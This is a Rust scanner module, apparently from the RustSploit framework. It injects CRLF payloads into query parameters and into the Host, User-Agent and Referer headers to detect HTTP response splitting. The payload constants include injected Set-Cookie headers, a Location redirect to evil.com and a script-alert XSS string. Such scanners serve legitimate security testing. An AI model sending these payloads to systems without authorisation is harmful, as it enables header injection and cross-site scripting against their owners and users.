use anyhow::{Context, Result};
use colored::Colorize;
use std::time::Duration;

use crate::module::{Finding, FindingKind, ModuleCtx, ModuleOutcome};
use crate::module_info::{ModuleInfo, ModuleRank};

/// CRLF payloads injected into URL query parameters to detect HTTP response
/// splitting / header injection vulnerabilities.
const CRLF_PAYLOADS: &[(&str, &str)] = &[
    ("crlf_test", "%0d%0aInjected-Header:%20crlf-vuln"),
    ("crlf_setcookie", "%0d%0aSet-Cookie:%20crlf=1;%20Path=/"),
    ("crlf_location", "%0d%0aLocation:%20https://evil.com"),
    ("crlf_xss", "%0d%0a%0d%0a<script>alert(1)</script>"),
];

/// Header values injected into Host / User-Agent / Referer.
const CRLF_HEADER_PAYLOADS: &[(&str, &str)] = &[
    ("Host", "evil.com%0d%0aInjected:%20crlf-host"),
    ("User-Agent", "Mozilla/5.0%0d%0aInjected:%20crlf-ua"),
    ("Referer", "https://google.com%0d%0aInjected:%20crlf-ref"),
];

/// Response header as text (empty when absent/non-utf8 — logged by caller sites).
fn header_text(headers: &reqwest::header::HeaderMap, name: &str) -> String {
    match headers.get(name) {
        Some(v) => match v.to_str() {
            Ok(s) => s.to_string(),
            Err(e) => {
                crate::meprintln!(
                    "[!] CRLF scanner: non-utf8 '{}' response header: {}",
                    name,
                    e
                );
                String::new()
            }
        },
        None => String::new(),
    }
}

/// Per-payload injected-header evidence in a response.
///
/// Each payload carries a DISTINCT marker: the generic `Injected:` substring
/// check used for all of them matched the wrong payloads and missed
/// Set-Cookie/Location splitting entirely. `baseline_location` guards the
/// Location check against a redirect the target always sends.
fn injected_header_evidence(
    headers: &reqwest::header::HeaderMap,
    payload_name: &str,
    baseline_location: &str,
) -> bool {
    match payload_name {
        "crlf_test" => headers.contains_key("injected-header"),
        "crlf_setcookie" => headers
            .get_all(reqwest::header::SET_COOKIE)
            .iter()
            .any(|v| match v.to_str() {
                Ok(s) => s.contains("crlf=1"),
                Err(e) => {
                    tracing::debug!("non-utf8 Set-Cookie header in CRLF check: {}", e);
                    false
                }
            }),
        "crlf_location" => {
            headers
                .get_all(reqwest::header::LOCATION)
                .iter()
                .any(|v| match v.to_str() {
                    Ok(s) => {
                        let trimmed = s.trim();
                        !trimmed.is_empty()
                            && trimmed != baseline_location
                            && trimmed.to_ascii_lowercase().starts_with("https://evil.com")
                    }
                    Err(e) => {
                        tracing::debug!("non-utf8 Location header in CRLF check: {}", e);
                        false
                    }
                })
        }
        _ => false,
    }
}

pub(crate) async fn run(ctx: &ModuleCtx) -> Result<ModuleOutcome> {
    let target = ctx
        .target
        .as_single()
        .context("crlf_scanner requires a single-host target")?;

    let port = ctx.options.get_or("port", 443u16);
    let timeout_secs = ctx.options.get_or("timeout", 10u64).clamp(1, 60);

    if ctx.prompt_only {
        return Ok(ModuleOutcome::ok());
    }

    let host = crate::utils::sanitize::sanitize_host(target);
    if host.is_empty() {
        anyhow::bail!("crlf_scanner: empty host after sanitizing '{}'", target);
    }

    crate::mprintln!(
        "{}",
        format!("[*] CRLF Scanner — target: {}", target).cyan()
    );

    let client = crate::utils::build_http_client(Duration::from_secs(timeout_secs))?;
    let scheme = crate::utils::exploit_helper::scheme_for(port);
    let base_url = crate::utils::sanitize::build_base_url(scheme, &host, port);

    let mut outcome = ModuleOutcome::ok();
    let mut tested = 0u32;
    let mut vulnerable = 0u32;

    if ctx.is_cancelled() {
        return Ok(outcome);
    }

    // Baseline response headers (for Location/Set-Cookie diffing).
    ctx.rate_limit(&host).await;
    let baseline_location = match client.get(&base_url).send().await {
        Ok(resp) => header_text(resp.headers(), "location"),
        Err(e) => {
            crate::meprintln!("[-] CRLF baseline request failed: {:#}", e);
            String::new()
        }
    };

    // Phase 1: Query-parameter injection
    crate::mprintln!("{}", "[*] Phase 1: Query-parameter CRLF injection".dimmed());
    for (param_name, payload) in CRLF_PAYLOADS {
        if ctx.is_cancelled() {
            break;
        }
        ctx.rate_limit(&host).await;
        let url = format!("{}/?{}={}", base_url, param_name, payload);
        match client.get(&url).send().await {
            Ok(resp) => {
                tested += 1;
                // Per-payload injected-header evidence in the RESPONSE headers
                // (a real injected header is response splitting; reflection
                // in the body is not).
                if injected_header_evidence(resp.headers(), param_name, &baseline_location) {
                    let msg = format!(
                        "CRLF header injection via query param '{}': injected response header observed (response splitting)",
                        param_name
                    );
                    crate::mprintln!("{}", format!("[+] {}", msg).green());
                    outcome.findings.push(Finding {
                        target: target.to_string(),
                        kind: FindingKind::Vulnerable,
                        message: msg,
                        data: Some(serde_json::json!({"param": param_name, "payload": payload})),
                    });
                    vulnerable += 1;
                }
                // Body reflection is NOT splitting — report as Note only.
                let body = match crate::utils::network::read_http_body_text_capped(
                    resp,
                    crate::utils::network::DEFAULT_BODY_CAP,
                )
                .await
                {
                    Ok(b) => b,
                    Err(e) => {
                        crate::meprintln!(
                            "[-] Failed to read body for CRLF test on param '{}': {}",
                            param_name,
                            e
                        );
                        continue;
                    }
                };
                if body.contains("Injected-Header:")
                    || body.contains("Injected:")
                    || body.contains("<script>alert(1)</script>")
                {
                    let msg = format!(
                        "CRLF payload reflected in response body via query param '{}' (reflection only — header splitting not confirmed)",
                        param_name
                    );
                    crate::mprintln!("{}", format!("[*] {}", msg).yellow());
                    outcome.findings.push(Finding {
                        target: target.to_string(),
                        kind: FindingKind::Note,
                        message: msg,
                        data: Some(serde_json::json!({"param": param_name, "payload": payload})),
                    });
                }
            }
            Err(e) => {
                crate::meprintln!("[-] CRLF param '{}' request failed: {:#}", param_name, e);
            }
        }
    }

    // Phase 2: Header injection
    crate::mprintln!("{}", "[*] Phase 2: Header CRLF injection".dimmed());
    for (header_name, payload) in CRLF_HEADER_PAYLOADS {
        if ctx.is_cancelled() {
            break;
        }
        ctx.rate_limit(&host).await;
        let req = match client
            .get(&base_url)
            .header(*header_name, *payload)
            .send()
            .await
        {
            Ok(r) => r,
            Err(e) => {
                crate::meprintln!("[-] CRLF header '{}' request failed: {:#}", header_name, e);
                continue;
            }
        };
        tested += 1;
        // reqwest rejects literal CR/LF in header values, so these payloads
        // travel %-encoded and only a server that decodes then re-emits them
        // into response headers can split. Evidence = an actual injected
        // response header (name from the payload tail), not a substring in a
        // debug dump of unrelated headers.
        let injected_name = payload
            .rsplit("%0d%0a")
            .next()
            .and_then(|tail| tail.split(['%', ':']).next())
            .unwrap_or("");
        let header_split_observed = !injected_name.is_empty()
            && req
                .headers()
                .keys()
                .any(|k| k.as_str().eq_ignore_ascii_case(injected_name));
        if header_split_observed {
            let msg = format!(
                "CRLF header injection via '{}' header: injected '{}' response header observed",
                header_name, injected_name
            );
            crate::mprintln!("{}", format!("[+] {}", msg).green());
            outcome.findings.push(Finding {
                target: target.to_string(),
                kind: FindingKind::Vulnerable,
                message: msg,
                data: Some(
                    serde_json::json!({"header": header_name, "injected_header": injected_name}),
                ),
            });
            vulnerable += 1;
        }
    }

    crate::mprintln!();
    crate::mprintln!("{}", "=== CRLF Scan Summary ===".bold());
    crate::mprintln!("  Target:         {}", target);
    crate::mprintln!("  Payloads sent:  {}", tested);
    crate::mprintln!("  Vulnerabilities: {}", vulnerable);

    Ok(outcome)
}

pub(crate) fn info() -> ModuleInfo {
    ModuleInfo {
        name: "CRLF / HTTP Header Injection Scanner".to_string(),
        description: "Injects CRLF payloads into URL query parameters and HTTP headers (Host, User-Agent, Referer) to detect HTTP response splitting and header injection vulnerabilities.".to_string(),
        authors: vec!["RustSploit Contributors".to_string()],
        references: vec!["https://owasp.org/www-community/attacks/CRLF_Injection".to_string()],
        disclosure_date: None,
        rank: ModuleRank::Normal,
        default_port: Some(443),
    }
}

crate::register_native_module!(crate::module::Category::Scanners, "crlf_scanner", native);
